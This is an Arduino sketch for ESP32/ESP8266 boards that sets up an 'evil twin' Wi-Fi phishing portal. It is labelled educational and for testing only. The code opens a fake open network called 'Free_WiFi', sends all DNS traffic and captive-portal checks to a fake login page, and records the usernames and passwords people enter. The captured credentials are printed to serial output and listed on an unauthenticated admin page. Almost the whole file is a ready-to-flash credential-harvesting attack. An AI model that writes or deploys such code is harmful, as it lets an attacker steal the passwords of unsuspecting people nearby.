/**
 * Captive Portal - Evil Twin (Educational)
 * Creates a fake AP to demonstrate WiFi phishing
 * FOR EDUCATIONAL/TESTING PURPOSES ONLY
 * 
 * ⚠️ WARNING: Use only on your own networks for security testing
 */

#include <Arduino.h>
#include <DNSServer.h>

#ifdef ESP32
  #include <WiFi.h>
  #include <AsyncTCP.h>
#elif defined(ESP8266)
  #include <ESP8266WiFi.h>
  #include <ESPAsyncTCP.h>
#endif

#include <ESPAsyncWebServer.h>

// ============ CONFIGURATION ============
// Name your fake AP (can mimic a real network for testing)
const char* AP_SSID = "Free_WiFi";
const char* AP_PASSWORD = "";  // Open network

// DNS Server
const byte DNS_PORT = 53;
DNSServer dnsServer;

// Web Server
AsyncWebServer server(80);

// Captured credentials storage
#define MAX_CREDENTIALS 10
struct Credential {
  String username;
  String password;
  String timestamp;
};

Credential capturedCreds[MAX_CREDENTIALS];
int credCount = 0;

// ============ HTML PAGES ============
const char LOGIN_PAGE[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html>
<head>
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>WiFi Login</title>
  <style>
    * { margin: 0; padding: 0; box-sizing: border-box; }
    body { 
      font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
      background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
      min-height: 100vh;
      display: flex;
      align-items: center;
      justify-content: center;
    }
    .container {
      background: white;
      padding: 40px;
      border-radius: 20px;
      box-shadow: 0 20px 60px rgba(0,0,0,0.3);
      max-width: 400px;
      width: 90%;
    }
    .logo {
      text-align: center;
      font-size: 48px;
      margin-bottom: 20px;
    }
    h1 {
      text-align: center;
      color: #333;
      margin-bottom: 10px;
    }
    p {
      text-align: center;
      color: #666;
      margin-bottom: 30px;
    }
    .form-group {
      margin-bottom: 20px;
    }
    label {
      display: block;
      margin-bottom: 5px;
      color: #333;
      font-weight: 500;
    }
    input {
      width: 100%;
      padding: 15px;
      border: 2px solid #e0e0e0;
      border-radius: 10px;
      font-size: 16px;
      transition: border-color 0.3s;
    }
    input:focus {
      outline: none;
      border-color: #667eea;
    }
    button {
      width: 100%;
      padding: 15px;
      background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
      color: white;
      border: none;
      border-radius: 10px;
      font-size: 18px;
      font-weight: bold;
      cursor: pointer;
      transition: transform 0.2s;
    }
    button:hover {
      transform: scale(1.02);
    }
    .footer {
      text-align: center;
      margin-top: 20px;
      font-size: 12px;
      color: #999;
    }
  </style>
</head>
<body>
  <div class="container">
    <div class="logo">📶</div>
    <h1>WiFi Login</h1>
    <p>Please sign in to access the internet</p>
    <form action="/login" method="POST">
      <div class="form-group">
        <label>Email or Username</label>
        <input type="text" name="username" placeholder="Enter your email" required>
      </div>
      <div class="form-group">
        <label>Password</label>
        <input type="password" name="password" placeholder="Enter your password" required>
      </div>
      <button type="submit">Sign In</button>
    </form>
    <div class="footer">
      By signing in, you agree to our Terms of Service
    </div>
  </div>
</body>
</html>
)rawliteral";

const char SUCCESS_PAGE[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html>
<head>
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Connected</title>
  <style>
    body { 
      font-family: -apple-system, BlinkMacSystemFont, sans-serif;
      background: linear-gradient(135deg, #00c853 0%, #00e676 100%);
      min-height: 100vh;
      display: flex;
      align-items: center;
      justify-content: center;
      color: white;
      text-align: center;
    }
    .container { padding: 40px; }
    .icon { font-size: 80px; margin-bottom: 20px; }
    h1 { margin-bottom: 10px; }
    p { opacity: 0.9; }
  </style>
</head>
<body>
  <div class="container">
    <div class="icon">✅</div>
    <h1>Connected!</h1>
    <p>You now have internet access.</p>
    <p style="margin-top: 20px; font-size: 14px;">Redirecting...</p>
  </div>
  <script>
    setTimeout(function() {
      window.location.href = 'http://www.google.com';
    }, 3000);
  </script>
</body>
</html>
)rawliteral";

const char ADMIN_PAGE[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html>
<head>
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Admin Panel</title>
  <style>
    * { margin: 0; padding: 0; box-sizing: border-box; }
    body { font-family: system-ui; background: #1a1a2e; color: #eee; padding: 20px; }
    h1 { text-align: center; margin-bottom: 20px; }
    table { width: 100%; border-collapse: collapse; margin-top: 20px; }
    th, td { padding: 12px; text-align: left; border-bottom: 1px solid #333; }
    th { background: #16213e; }
    tr:hover { background: #16213e33; }
    .stats { display: grid; grid-template-columns: repeat(3, 1fr); gap: 15px; margin-bottom: 20px; }
    .stat-box { background: #16213e; padding: 20px; border-radius: 10px; text-align: center; }
    .stat-value { font-size: 2em; color: #00d9ff; }
    .stat-label { color: #888; margin-top: 5px; }
    .btn { padding: 10px 20px; background: #ff4444; color: white; border: none; border-radius: 5px; cursor: pointer; }
  </style>
</head>
<body>
  <h1>🔐 Captive Portal Admin</h1>
  
  <div class="stats">
    <div class="stat-box">
      <div class="stat-value">%CRED_COUNT%</div>
      <div class="stat-label">Captured</div>
    </div>
    <div class="stat-box">
      <div class="stat-value">%CLIENT_COUNT%</div>
      <div class="stat-label">Connected</div>
    </div>
    <div class="stat-box">
      <div class="stat-value">%UPTIME%</div>
      <div class="stat-label">Uptime (min)</div>
    </div>
  </div>
  
  <h2>📋 Captured Credentials</h2>
  <table>
    <tr>
      <th>#</th>
      <th>Username</th>
      <th>Password</th>
      <th>Time</th>
    </tr>
    %CREDENTIALS%
  </table>
  
  <br>
  <button class="btn" onclick="if(confirm('Clear all?')) location.href='/clear'">Clear All</button>
  
  <script>
    setTimeout(function() { location.reload(); }, 10000);
  </script>
</body>
</html>
)rawliteral";

// ============ FUNCTIONS ============
String getTimestamp() {
  unsigned long s = millis() / 1000;
  int mins = (s / 60) % 60;
  int hrs = s / 3600;
  char buf[10];
  sprintf(buf, "%02d:%02d", hrs, mins);
  return String(buf);
}

void saveCredential(String username, String password) {
  if (credCount < MAX_CREDENTIALS) {
    capturedCreds[credCount].username = username;
    capturedCreds[credCount].password = password;
    capturedCreds[credCount].timestamp = getTimestamp();
    credCount++;
    
    Serial.println("\n🎣 CREDENTIAL CAPTURED!");
    Serial.println("   Username: " + username);
    Serial.println("   Password: " + password);
  }
}

String buildCredTable() {
  String html = "";
  if (credCount == 0) {
    html = "<tr><td colspan='4' style='text-align:center'>No credentials captured yet</td></tr>";
  } else {
    for (int i = credCount - 1; i >= 0; i--) {
      html += "<tr><td>" + String(i + 1) + "</td>";
      html += "<td>" + capturedCreds[i].username + "</td>";
      html += "<td>" + capturedCreds[i].password + "</td>";
      html += "<td>" + capturedCreds[i].timestamp + "</td></tr>";
    }
  }
  return html;
}

// ============ SETUP ============
void setup() {
  Serial.begin(115200);
  delay(1000);
  
  Serial.println("\n⚠️ Captive Portal (Educational)");
  Serial.println("================================");
  Serial.println("\n🚨 FOR SECURITY TESTING ONLY!");
  Serial.println("   Unauthorized use is ILLEGAL\n");
  
  // Start Access Point
  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID, AP_PASSWORD);
  
  Serial.printf("📡 AP Started: %s\n", AP_SSID);
  Serial.printf("   IP: %s\n", WiFi.softAPIP().toString().c_str());
  
  // Start DNS Server (redirect all domains to us)
  dnsServer.start(DNS_PORT, "*", WiFi.softAPIP());
  Serial.println("🌐 DNS Server started");
  
  // Serve login page on any request
  server.on("/", HTTP_GET, [](AsyncWebServerRequest *request){
    request->send(200, "text/html", LOGIN_PAGE);
  });
  
  // Handle captive portal detection
  server.on("/generate_204", HTTP_GET, [](AsyncWebServerRequest *request){
    request->redirect("/");
  });
  server.on("/hotspot-detect.html", HTTP_GET, [](AsyncWebServerRequest *request){
    request->redirect("/");
  });
  server.on("/connecttest.txt", HTTP_GET, [](AsyncWebServerRequest *request){
    request->redirect("/");
  });
  server.on("/ncsi.txt", HTTP_GET, [](AsyncWebServerRequest *request){
    request->redirect("/");
  });
  
  // Handle login form submission
  server.on("/login", HTTP_POST, [](AsyncWebServerRequest *request){
    String username = "";
    String password = "";
    
    if (request->hasParam("username", true)) {
      username = request->getParam("username", true)->value();
    }
    if (request->hasParam("password", true)) {
      password = request->getParam("password", true)->value();
    }
    
    saveCredential(username, password);
    
    request->send(200, "text/html", SUCCESS_PAGE);
  });
  
  // Admin panel (access via IP directly)
  server.on("/admin", HTTP_GET, [](AsyncWebServerRequest *request){
    String html = ADMIN_PAGE;
    html.replace("%CRED_COUNT%", String(credCount));
    html.replace("%CLIENT_COUNT%", String(WiFi.softAPgetStationNum()));
    html.replace("%UPTIME%", String(millis() / 60000));
    html.replace("%CREDENTIALS%", buildCredTable());
    request->send(200, "text/html", html);
  });
  
  // Clear credentials
  server.on("/clear", HTTP_GET, [](AsyncWebServerRequest *request){
    credCount = 0;
    Serial.println("🗑️ Credentials cleared");
    request->redirect("/admin");
  });
  
  // Catch-all handler
  server.onNotFound([](AsyncWebServerRequest *request){
    request->redirect("/");
  });
  
  server.begin();
  Serial.println("🌐 Web Server started");
  
  Serial.println("\n✅ Captive Portal Ready!");
  Serial.println("   Admin Panel: http://" + WiFi.softAPIP().toString() + "/admin\n");
}

// ============ LOOP ============
void loop() {
  dnsServer.processNextRequest();
  
  // Print stats periodically
  static unsigned long lastPrint = 0;
  if (millis() - lastPrint > 30000) {
    lastPrint = millis();
    Serial.printf("📊 Clients: %d | Captured: %d\n", 
                  WiFi.softAPgetStationNum(), credCount);
  }
}
